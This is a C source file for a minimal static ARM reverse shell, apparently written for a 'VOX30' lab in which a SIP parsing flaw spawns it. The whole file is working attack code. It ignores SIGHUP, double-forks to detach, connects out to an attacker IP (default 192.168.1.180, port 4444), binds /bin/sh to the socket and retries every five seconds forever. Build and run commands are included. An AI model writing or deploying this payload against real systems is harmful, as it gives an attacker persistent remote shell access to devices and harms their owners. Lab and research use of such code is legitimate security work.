/*
 * rev_shell.c - minimal static ARM reverse shell for the VOX30 lab.
 *
 * Build:
 *   arm-linux-gnueabi-gcc -static -O2 -o rev_shell rev_shell.c
 *
 * Run on the device:
 *   ./rev_shell <attacker-ip> [port]
 *
 * Defaults are the reference lab values. Change them for your own network.
 * The process detaches from the parent session and retries forever, so it
 * survives the SIP parse thread that spawned it.
 */
#include <sys/socket.h>
#include <netinet/in.h>
#include <arpa/inet.h>
#include <unistd.h>
#include <signal.h>
#include <stdlib.h>

int main(int argc, char **argv) {
    int fd;
    const char *host = (argc > 1) ? argv[1] : "192.168.1.180";
    int port = (argc > 2) ? atoi(argv[2]) : 4444;
    struct sockaddr_in addr;

    signal(SIGHUP, SIG_IGN);            /* survive parent/thread teardown   */
    setsid();                           /* new session, detach from tty/pgrp*/
    if (fork()) _exit(0);               /* double-fork -> orphan, reparented*/

    addr.sin_family = AF_INET;
    addr.sin_port   = htons((unsigned short)port);
    addr.sin_addr.s_addr = inet_addr(host);

    for (;;) {
        fd = socket(AF_INET, SOCK_STREAM, 0);
        if (connect(fd, (struct sockaddr *)&addr, sizeof(addr)) == 0) {
            dup2(fd, 0); dup2(fd, 1); dup2(fd, 2);
            execve("/bin/sh", NULL, NULL);
            _exit(0);
        }
        close(fd);
        sleep(5);                       /* retry forever every 5 s          */
    }
}
